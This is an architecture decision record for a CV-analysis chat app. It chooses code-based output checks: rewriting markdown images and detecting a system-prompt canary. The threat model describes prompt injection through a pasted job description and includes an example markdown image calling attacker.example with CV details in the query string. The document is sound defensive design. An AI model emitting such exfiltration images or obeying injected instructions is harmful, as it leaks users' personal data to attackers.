# 0009. Output checks before model text is shown

**Status:** accepted, 2026-12-04. Amended the same day: the canary comes from the environment,
and slice 3.3 is split into 3.3a (canary) and 3.3b (images).

## Context

Slices 3.1 and 3.2 defend the input: a defensive system prompt, escaped XML delimiters, and an
input guard (ADR 0008). None of them looks at what the model writes back, and every reply is drawn
with `st.markdown` or `st.write_stream`.

If an injection gets past both input layers, for example a hidden line in a pasted job description,
the model can be made to write harmful output:

1. **Image exfiltration:** a markdown image such as `![](https://attacker.example/?d=<CV details>)`.
   The browser fetches the URL as soon as the image is drawn, with no click, even mid-stream, and
   the query string carries the user's data to the attacker.
2. **System prompt leak:** the model quotes its own instructions.

Raw HTML such as `<img>` is not a risk: no call uses `unsafe_allow_html`, so Streamlit shows it as
text.

## Options

1. **Deterministic code checks** on every reply: neutralise markdown images, and detect a leak with
   a canary, a unique marker string hidden in the system prompt that never belongs in an answer.
2. **LLM output guard:** a second Luna call classifies each reply before it is shown.

## Decision

Option 1, applied to every reply: the streamed fit analysis, each interviewer message and the
scorecard text fields.

- **Images:** `![alt](url)` is rewritten to plain text before rendering, so no request is made.
  The stream is checked piece by piece, holding back a trailing `!` until the next piece, so an
  image split across two chunks is still caught.
- **Ordinary links** `[text](url)` are left alone: they need a click, and a fit analysis may
  legitimately cite a URL from the job description.
- **Leak:** a reply containing the canary is replaced with "This reply was withheld." For the
  streamed fit analysis, the saved reply is replaced after the stream ends, because the text has
  already been shown.
- **Canary source:** the value is the environment variable `PROMPT_CANARY`, read with
  `load_canary()` in `config.py`. `defensive_rules.md` holds a `$canary` placeholder, filled in
  when the prompt is built, and the check compares replies against the same value. The repo is
  public, so a canary written in the prompt file would be known to anyone reading it, and an
  attacker could tell the model to avoid it. A missing or too short value raises `ConfigError`
  instead of falling back to a default, so the check cannot be switched off silently. It is kept
  out of `Settings` so the scripts that only call the API do not need it.
- **Logging:** each check that fires writes a `logger.warning` with the event kind and, for images,
  only the host. Never the full URL or the reply, which may contain CV data.

## Consequences

- **Free and instant:** no extra call, no extra latency, and it works on streamed text.
- **Rotation and tests:** changing the value stops old logs from matching. Tests never use the
  real value: they pass a fake one.
- **Narrow:** the canary catches verbatim leaks only, not a paraphrase or summary of the rules, and
  the image check covers markdown image syntax only. Slice 3.4 tests both.
- **Streamed leaks are shown before they are caught:** the user may briefly see leaked text before
  it is withheld. Accepted, because the system prompt holds no secrets; the canary mainly makes
  leaks visible in the logs and the attack log (slice 3.5).
- **Rejected option 2:** a third call per answer, and it cannot check streamed text before it is
  shown, which is the moment the image risk happens.
- **Production upgrade (alerting & forensics):** in production, a `canary_leak` warning should
  trigger an alarm (e.g. Sentry/Datadog/Slack), capture the triggering input in a separate
  access-controlled, short-TTL, PII-redacted security audit store for reproduction, and rotate
  `PROMPT_CANARY`. Kept out of plain app logs here so CV PII is never written to logs.
